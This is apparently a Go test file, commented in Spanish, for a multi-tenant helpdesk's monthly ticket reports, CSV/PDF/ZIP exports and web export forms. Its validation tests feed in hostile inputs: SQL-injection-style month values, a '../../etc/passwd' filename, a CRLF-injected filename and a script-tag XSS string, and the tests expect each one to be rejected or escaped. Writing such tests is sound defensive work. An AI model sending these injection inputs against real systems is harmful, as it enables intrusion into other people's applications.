		t.Errorf("global en Globex en marzo: %+v", r)
	}

	// Administrador y agente de Acme ven la organización entera y nada de Globex.
	for _, who := range []cred{acmeAdmin, acmeAgent} {
		_, r, _ = a.monthly(a.token(who), "month=2025-01")
		if r.Totals.Total != 3 || rowNamed(r, nAndres) != nil {
			t.Errorf("%s en enero: %+v", who.email, r)
		}
	}
	_, r, _ = a.monthly(a.token(globexAdmin), "month=2025-01")
	if r.Totals != (monthlyRow{Open: 1, Total: 1}) || rowNamed(r, nAlicia) != nil || rowNamed(r, nAndres) == nil {
		t.Errorf("administrador de Globex: %+v", r)
	}

	// El cliente de Acme solo cuenta sus tickets (1, 2, 4, 5 y 8).
	cust := a.token(acmeCustomer)
	_, r, _ = a.monthly(cust, "month=2025-01")
	if r.Totals != (monthlyRow{Open: 1, InProgress: 1, Total: 2}) || rowNamed(r, nAlicia).OnHold != 0 {
		t.Errorf("cliente en enero (no cuenta el 3, creado por el agente): %+v", r)
	}
	_, r, _ = a.monthly(cust, "month=2025-02")
	if r.Totals != (monthlyRow{InProgress: 1, Resolved: 1, Total: 2}) || r.Totals.Closed != 0 {
		t.Errorf("cliente en febrero (no cuenta el 6, creado por el administrador): %+v", r)
	}
	_, r, _ = a.monthly(cust, "month=2025-03")
	if r.Totals != (monthlyRow{Open: 1, Total: 1}) {
		t.Errorf("cliente en marzo (no cuenta el 7): %+v", r)
	}
	// El cliente de Globex nunca ve datos de Acme.
	_, r, _ = a.monthly(a.token(globexCustomer), "month=2025-01")
	if r.Totals.Total != 1 || rowNamed(r, nAlicia) != nil {
		t.Errorf("cliente de Globex: %+v", r)
	}

	// Elegir la organización de otro es «no encontrado».
	for _, c := range []struct {
		who cred
		org int
	}{{acmeAdmin, globexID}, {acmeAgent, globexID}, {acmeCustomer, globexID}, {globexAdmin, acmeID}} {
		status, _, raw := a.monthly(a.token(c.who), fmt.Sprintf("month=2025-01&organization_id=%d", c.org))
		expect(t, c.who.email+" pide otra organización", status, raw, http.StatusNotFound, "not_found")
	}
	if status, _, _ := a.monthly(a.token(acmeAdmin), fmt.Sprintf("month=2025-01&organization_id=%d", acmeID)); status != 200 {
		t.Errorf("indicar la propia organización es válido: %d", status)
	}
	status, _, raw := a.monthly("", "month=2025-01")
	expect(t, "sin token", status, raw, http.StatusUnauthorized, "missing_token")
}

func TestMonthlyReportDefaultsAndErrors(t *testing.T) {
	a := newTestApp(t, testConfig())
	admin := a.token(acmeAdmin)

	_, r, _ := a.monthly(admin, "")
	if r.Month != time.Now().UTC().Format("2006-01") {
		t.Errorf("sin month se usa el mes actual: %q", r.Month)
	}
	for _, q := range []string{"month=2025-13", "month=2025-00", "month=2025", "month=febrero", "month=2025-2", "month=2025-02-01", "month=%27+OR+1%3D1",
		"foo=bar", "month=2025-01&month=2025-02", "organization_id=abc", "organization_id=0", "format=csv", "status=open"} {
		status, _, raw := a.monthly(admin, q)
		if status != http.StatusBadRequest || errCode(t, raw) != "invalid_query" {
			t.Errorf("?%s: estado %d (%s)", q, status, raw)
		}
	}
	_, _, raw := a.monthly(admin, "month=2025-13")
	if !strings.Contains(string(raw), `"month"`) || !strings.Contains(string(raw), "AAAA-MM") {
		t.Errorf("el error explica el formato: %s", raw)
	}
}

func TestMonthlyReportFollowsChangesToTickets(t *testing.T) {
	a := newTestApp(t, testConfig())
	admin, agent := a.token(acmeAdmin), a.token(acmeAgent)
	agentID := a.userID(admin, acmeID, acmeAgent.email)

	_, r, _ := a.monthly(admin, "month=2025-01")
	if unassignedRow(r).Open != 1 || rowNamed(r, nAlicia).Open != 0 {
		t.Fatalf("estado inicial: %+v", r.Agents)
	}
	// Asignar el ticket 1 y cerrar el 2 cambia el informe.
	a.api("PUT", a.tpath(1, "/assignee"), agent, m{"assignee_id": agentID})
	a.api("PUT", a.tpath(2, "/status"), agent, m{"status": "closed"})
	_, r, _ = a.monthly(admin, "month=2025-01")
	alicia := rowNamed(r, nAlicia)
	if unassignedRow(r) != nil || alicia.Open != 1 || alicia.Closed != 1 || alicia.OnHold != 1 || alicia.InProgress != 0 || alicia.Total != 3 {
		t.Errorf("tras los cambios: %+v", r.Agents)
	}
	// Eliminar un ticket lo quita del informe.
	a.api("DELETE", a.tpath(3, ""), admin, nil)
	_, r, _ = a.monthly(admin, "month=2025-01")
	if r.Totals != (monthlyRow{Open: 1, Closed: 1, Total: 2}) {
		t.Errorf("tras eliminar: %+v", r.Totals)
	}
	// Un ticket nuevo cuenta en el mes actual.
	a.api("POST", "/api/v1/tickets", a.token(acmeCustomer), m{"title": "Nuevo", "description": "d"})
	_, r, _ = a.monthly(admin, "")
	if r.Totals.Open != 1 || unassignedRow(r) == nil {
		t.Errorf("mes actual: %+v", r)
	}
}

func TestMonthlyReportExports(t *testing.T) {
	a := newTestApp(t, testConfig())
	admin := a.token(acmeAdmin)

	resp, body := a.raw("/api/v1/reports/monthly/export?month=2025-02", admin)
	if resp.StatusCode != 200 || resp.Header.Get("Content-Type") != "text/csv; charset=utf-8" || downloadName(t, resp) != "informe-mensual-2025-02.csv" {
		t.Fatalf("CSV: estado %d, %q", resp.StatusCode, resp.Header.Get("Content-Disposition"))
	}
	want := [][]string{
		{"month", "agent_id", "agent_name", "open", "in_progress", "on_hold", "resolved", "closed", "total"},
		{"2025-02", strconv.Itoa(a.userID(admin, acmeID, acmeAgent.email)), nAlicia, "0", "0", "0", "1", "1", "2"},
		{"2025-02", strconv.Itoa(a.userID(admin, acmeID, acmeAdmin.email)), nOscar, "0", "1", "0", "0", "0", "1"},
		{"2025-02", "", "Total", "0", "1", "0", "1", "1", "3"},
	}
	rows := csvRows(t, body)
	if len(rows) != len(want) {
		t.Fatalf("CSV: %q", rows)
	}
	for i := range want {
		if !slices.Equal(rows[i], want[i]) {
			t.Errorf("fila %d:\n got %q\nwant %q", i, rows[i], want[i])
		}
	}

	// Enero incluye la fila de tickets sin agente, antes de la de totales.
	_, body = a.raw("/api/v1/reports/monthly/export?month=2025-01", admin)
	rows = csvRows(t, body)
	if len(rows) != 4 || rows[2][2] != "Sin asignar" || rows[2][1] != "" || rows[2][3] != "1" || rows[3][2] != "Total" || rows[3][8] != "3" {
		t.Errorf("enero: %q", rows)
	}

	resp, body = a.raw("/api/v1/reports/monthly/export?month=2025-02&format=pdf&filename=Resumen+de+febrero", admin)
	if resp.StatusCode != 200 || resp.Header.Get("Content-Type") != "application/pdf" || downloadName(t, resp) != "Resumen de febrero.pdf" {
		t.Fatalf("PDF: estado %d, %q", resp.StatusCode, resp.Header.Get("Content-Disposition"))
	}
	testutil.CheckPDF(t, body)
	text := testutil.PDFText(t, body)
	for _, w := range []string{"Informe mensual de tickets", "Mes: febrero de 2025", nAlicia, nOscar, "Abiertos", "Cerrados", "Total", "por Oscar Administrador de Organización"} {
		if !strings.Contains(text, w) {
			t.Errorf("falta %q en el PDF:\n%s", w, text)
		}
	}

	resp, body = a.raw("/api/v1/reports/monthly/export?month=2025-02&format=zip&filename=feb", admin)
	files := zipFiles(t, body)
	if resp.StatusCode != 200 || downloadName(t, resp) != "feb.zip" || len(files) != 2 || files["feb.csv"] == nil || files["feb.pdf"] == nil {
		t.Fatalf("ZIP: estado %d, %v", resp.StatusCode, files)
	}
	if got := csvRows(t, files["feb.csv"]); len(got) != 4 {
		t.Errorf("CSV del ZIP: %q", got)
	}
	testutil.CheckPDF(t, files["feb.pdf"])
	if !strings.Contains(testutil.PDFText(t, files["feb.pdf"]), "febrero de 2025") {
		t.Error("PDF del ZIP sin el mes")
	}

	// Sin month, el mes actual y el nombre lo indican.
	resp, _ = a.raw("/api/v1/reports/monthly/export", admin)
	if want := "informe-mensual-" + time.Now().UTC().Format("2006-01") + ".csv"; downloadName(t, resp) != want {
		t.Errorf("nombre por defecto: %q", downloadName(t, resp))
	}
	// Un mes vacío se exporta igual, con la fila de totales a cero.
	_, body = a.raw("/api/v1/reports/monthly/export?month=2024-06", admin)
	if rows := csvRows(t, body); len(rows) != 2 || rows[1][8] != "0" {
		t.Errorf("mes vacío: %q", rows)
	}
	_, body = a.raw("/api/v1/reports/monthly/export?month=2024-06&format=pdf", admin)
	if !strings.Contains(testutil.PDFText(t, body), "No hay tickets creados en este mes.") {
		t.Error("PDF vacío sin el aviso")
	}
}

func TestMonthlyReportExportRespectsVisibility(t *testing.T) {
	a := newTestApp(t, testConfig())
	cust := a.token(acmeCustomer)

	_, body := a.raw("/api/v1/reports/monthly/export?month=2025-02", cust)
	rows := csvRows(t, body)
	// El cliente solo cuenta sus tickets: no el 6 (cerrado), que creó el administrador.
	if rows[len(rows)-1][2] != "Total" || rows[len(rows)-1][7] != "0" || rows[len(rows)-1][8] != "2" {
		t.Errorf("totales del cliente: %q", rows)
	}
	_, pdf := a.raw("/api/v1/reports/monthly/export?month=2025-01&format=pdf", cust)
	if text := testutil.PDFText(t, pdf); strings.Contains(text, nAndres) || strings.Contains(text, "Globex") {
		t.Errorf("el PDF del cliente muestra datos de otra organización:\n%s", text)
	}
	resp, body := a.raw(fmt.Sprintf("/api/v1/reports/monthly/export?month=2025-01&organization_id=%d", globexID), cust)
	expect(t, "organización ajena", resp.StatusCode, body, http.StatusNotFound, "not_found")

	// Globex para su administrador, y Acme para el suyo: sin mezcla.
	_, body = a.raw("/api/v1/reports/monthly/export?month=2025-01&format=zip&filename=g", a.token(globexAdmin))
	for name, data := range zipFiles(t, body) {
		s := string(data)
		if strings.HasSuffix(name, ".pdf") {
			s = testutil.PDFText(t, data)
		}
		if strings.Contains(s, nAlicia) {
			t.Errorf("%s del administrador de Globex contiene un agente de Acme", name)
		}
		if !strings.Contains(s, nAndres) {
			t.Errorf("%s del administrador de Globex no contiene a su agente", name)
		}
	}
}

// ---------- Panel web ----------

func TestWebExportPage(t *testing.T) {
	a := newTestApp(t, testConfig())
	for name, c := range map[string]cred{"cliente": acmeCustomer, "agente": acmeAgent, "administrador": acmeAdmin, "global": global} {
		w := a.webAs(c)
		resp, body := w.do("GET", "/app/export", nil, nil)
		if resp.StatusCode != 200 {
			t.Errorf("%s: estado %d", name, resp.StatusCode)
			continue
		}
		for _, want := range []string{
			"<h1>Exportar</h1>", `action="/app/export/tickets"`, `action="/app/export/monthly"`,
			`name="format"`, `value="csv"`, `value="pdf"`, `value="zip"`, `name="filename"`, `name="q"`, `name="month"`,
			"hasta 5000 por archivo", `href="/app/export"`,
		} {
			if !strings.Contains(body, want) {
				t.Errorf("%s: falta %q", name, want)
			}
		}
		// Igual que en el listado, el filtro por agente solo lo tiene el personal de una organización.
		wantAssignee := name == "agente" || name == "administrador"
		if wantAssignee != strings.Contains(body, `name="assignee_id"`) {
			t.Errorf("%s: filtro por agente presente = %v, se esperaba %v", name, !wantAssignee, wantAssignee)
		}
	}
	anon := &webClient{a: a, c: &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}}
	for _, path := range []string{"/app/export", "/app/export/tickets", "/app/export/monthly"} {
		if resp, _ := anon.do("GET", path, nil, nil); resp.StatusCode != http.StatusSeeOther || location(resp) != "/app/login" {
			t.Errorf("anónimo en %s: estado %d, Location %q", path, resp.StatusCode, location(resp))
		}
	}
}

func TestWebTicketListLinksToTheExportWithItsFilters(t *testing.T) {
	a := newTestApp(t, testConfig())
	w := a.webAs(acmeAdmin)

	_, body := w.do("GET", "/app/tickets?q=vpn&status=open&priority=high&sort=title&dir=asc&limit=3&offset=3&notice=deleted", nil, nil)
	m := regexp.MustCompile(`href="(/app/export[^"]*)">Exportar estos resultados`).FindStringSubmatch(body)
	if m == nil {
		t.Fatalf("falta el enlace de exportación:\n%s", body)
	}
	link := strings.ReplaceAll(m[1], "&amp;", "&")
	u, _ := url.Parse(link)
	q := u.Query()
	if q.Get("q") != "vpn" || q.Get("status") != "open" || q.Get("priority") != "high" || q.Get("sort") != "title" || q.Get("dir") != "asc" {
		t.Errorf("el enlace conserva la búsqueda: %s", link)
	}
	for _, p := range []string{"limit", "offset", "notice"} {
		if q.Has(p) {
			t.Errorf("el enlace no debe arrastrar %q: %s", p, link)
		}
	}

	// La página de exportación llega con el formulario rellenado.
	resp, page := w.do("GET", link, nil, nil)
	if resp.StatusCode != 200 || !strings.Contains(page, `value="vpn"`) || !strings.Contains(page, `name="status" value="open" checked`) ||
		!strings.Contains(page, `name="priority" value="high" checked`) || !strings.Contains(page, `<option value="title" selected>`) {
		t.Errorf("formulario sin rellenar: estado %d", resp.StatusCode)
	}
}

func TestWebDownloadsRespectFiltersAndVisibility(t *testing.T) {
	a := newTestApp(t, testConfig())
	admin := a.webAs(acmeAdmin)

	resp, body := admin.do("GET", "/app/export/tickets?q=&status=open&status=closed&priority=&category=&tag=&assignee_id=&created_from=&created_to=&sort=id&dir=asc&format=csv&filename=", nil, nil)
	if resp.StatusCode != 200 || resp.Header.Get("Content-Type") != "text/csv; charset=utf-8" {
		t.Fatalf("estado %d, tipo %q", resp.StatusCode, resp.Header.Get("Content-Type"))
	}
	if got := csvIDs(t, []byte(body)); !slices.Equal(got, []int{1, 6, 7, 8}) {
		t.Errorf("abiertos y cerrados, por id: %v", got)
	}
	if !strings.HasPrefix(downloadName(t, resp), "tickets-") || !strings.HasSuffix(downloadName(t, resp), ".csv") {
		t.Errorf("nombre: %q", downloadName(t, resp))
	}
	if resp.Header.Get("Content-Security-Policy") == "" || resp.Header.Get("X-Content-Type-Options") != "nosniff" {
		t.Error("faltan cabeceras de seguridad en la descarga")
	}

	resp, body = admin.do("GET", "/app/export/tickets?format=zip&filename=Paquete+web&q=vpn", nil, nil)
	files := zipFiles(t, []byte(body))
	if resp.StatusCode != 200 || downloadName(t, resp) != "Paquete web.zip" || files["Paquete web.csv"] == nil || files["Paquete web.pdf"] == nil {
		t.Fatalf("ZIP: estado %d, %q", resp.StatusCode, resp.Header.Get("Content-Disposition"))
	}
	if ids := csvIDs(t, files["Paquete web.csv"]); !sameInts(ids, []int{1}) {
		t.Errorf("ZIP con búsqueda: %v", ids)
	}

	resp, body = admin.do("GET", "/app/export/tickets?format=pdf&priority=urgent", nil, nil)
	if resp.StatusCode != 200 || !strings.Contains(testutil.PDFText(t, []byte(body)), "Error 500 en el portal") {
		t.Errorf("PDF: estado %d", resp.StatusCode)
	}

	// Cada rol obtiene solo lo suyo también desde el panel.
	_, body = a.webAs(acmeCustomer).do("GET", "/app/export/tickets?sort=id&dir=asc", nil, nil)
	if got := csvIDs(t, []byte(body)); !slices.Equal(got, []int{1, 2, 4, 5, 8}) {
		t.Errorf("cliente: %v", got)
	}
	_, body = a.webAs(globexAgent).do("GET", "/app/export/tickets?format=zip&filename=x", nil, nil)
	if got := csvIDs(t, zipFiles(t, []byte(body))["x.csv"]); !sameInts(got, []int{9, 10, 11, 12}) {
		t.Errorf("agente de Globex: %v", got)
	}
	resp, _ = a.webAs(acmeAdmin).do("GET", fmt.Sprintf("/app/export/tickets?organization_id=%d", globexID), nil, nil)
	if resp.StatusCode != http.StatusNotFound {
		t.Errorf("otra organización: estado %d", resp.StatusCode)
	}

	// Informe mensual desde el panel.
	resp, body = admin.do("GET", "/app/export/monthly?month=2025-02&format=csv&filename=feb", nil, nil)
	rows := csvRows(t, []byte(body))
	if resp.StatusCode != 200 || downloadName(t, resp) != "feb.csv" || len(rows) != 4 || rows[3][8] != "3" {
		t.Errorf("informe mensual: estado %d, %q", resp.StatusCode, rows)
	}
	resp, body = admin.do("GET", "/app/export/monthly?month=2025-02&format=pdf", nil, nil)
	if resp.StatusCode != 200 || downloadName(t, resp) != "informe-mensual-2025-02.pdf" || !strings.Contains(testutil.PDFText(t, []byte(body)), "febrero de 2025") {
		t.Errorf("informe PDF: estado %d, %q", resp.StatusCode, resp.Header.Get("Content-Disposition"))
	}
}

func TestWebExportErrorsReturnToTheForm(t *testing.T) {
	a := newTestApp(t, testConfig())
	w := a.webAs(acmeAdmin)

	cases := []struct{ name, path, want string }{
		{"formato", "/app/export/tickets?format=exe&q=conservada", "debe ser csv, pdf o zip"},
		{"nombre con ruta", "/app/export/tickets?filename=../../etc/passwd", "nombre de archivo no válido"},
		{"nombre con salto de línea", "/app/export/tickets?filename=a%0D%0Ab", "nombre de archivo no válido"},
		{"nombre reservado", "/app/export/tickets?filename=CON", "nombre reservado"},
		{"filtro", "/app/export/tickets?created_from=ayer", "Búsqueda no válida"},
		{"orden", "/app/export/tickets?sort=password_hash", "Búsqueda no válida"},
		{"paginación", "/app/export/tickets?limit=5", "no se admite en las exportaciones"},
		{"informe: formato", "/app/export/monthly?month=2025-02&format=rar", "debe ser csv, pdf o zip"},
		{"informe: nombre", "/app/export/monthly?month=2025-02&filename=a/b", "nombre de archivo no válido"},
		{"informe: mes", "/app/export/monthly?month=2025-13", "el mes debe tener el formato AAAA-MM"},
		{"informe: mes vacío con basura", "/app/export/monthly?month=%27%3Bdrop", "el mes debe tener el formato AAAA-MM"},
	}
	for _, c := range cases {
		resp, body := w.do("GET", c.path, nil, nil)
		if resp.StatusCode != http.StatusBadRequest || !strings.Contains(body, c.want) || !strings.Contains(body, "<h1>Exportar</h1>") {
			t.Errorf("%s: estado %d, esperaba 400 con %q", c.name, resp.StatusCode, c.want)
		}
		if resp.Header.Get("Content-Disposition") != "" {
			t.Errorf("%s: un error no debe ser una descarga", c.name)
		}
	}
	// El formulario conserva lo escrito.
	_, body := w.do("GET", "/app/export/tickets?format=exe&q=mi+b%C3%BAsqueda&status=closed&filename=mi-nombre", nil, nil)
	for _, want := range []string{`value="mi búsqueda"`, `name="status" value="closed" checked`, `value="mi-nombre"`} {
		if !strings.Contains(body, want) {
			t.Errorf("el formulario debe conservar %q", want)
		}
	}
	// Una entrada hostil se escapa.
	evil := `"><script>alert(1)</script>`
	_, body = w.do("GET", "/app/export/tickets?format=exe&q="+url.QueryEscape(evil)+"&filename="+url.QueryEscape(evil), nil, nil)
	if strings.Contains(body, "<script>alert") {
		t.Error("el HTML no escapó la entrada del usuario")
	}
}

func TestWebExportTooLargeShowsAMessage(t *testing.T) {
	cfg := testConfig()
	cfg.ExportMaxRows = 3
	a := newTestApp(t, cfg)
	w := a.webAs(acmeAdmin)

	resp, body := w.do("GET", "/app/export/tickets?format=pdf", nil, nil)
	if resp.StatusCode != http.StatusUnprocessableEntity || !strings.Contains(body, "supera el máximo de 3 tickets") || !strings.Contains(body, "hasta 3 por archivo") {
		t.Errorf("estado %d", resp.StatusCode)
	}
	if resp.Header.Get("Content-Disposition") != "" {
		t.Error("un error no debe ser una descarga")
	}
	if resp, _ = w.do("GET", "/app/export/tickets?status=open", nil, nil); resp.StatusCode != 200 {
		t.Errorf("acotando la búsqueda se puede exportar: estado %d", resp.StatusCode)
	}
}
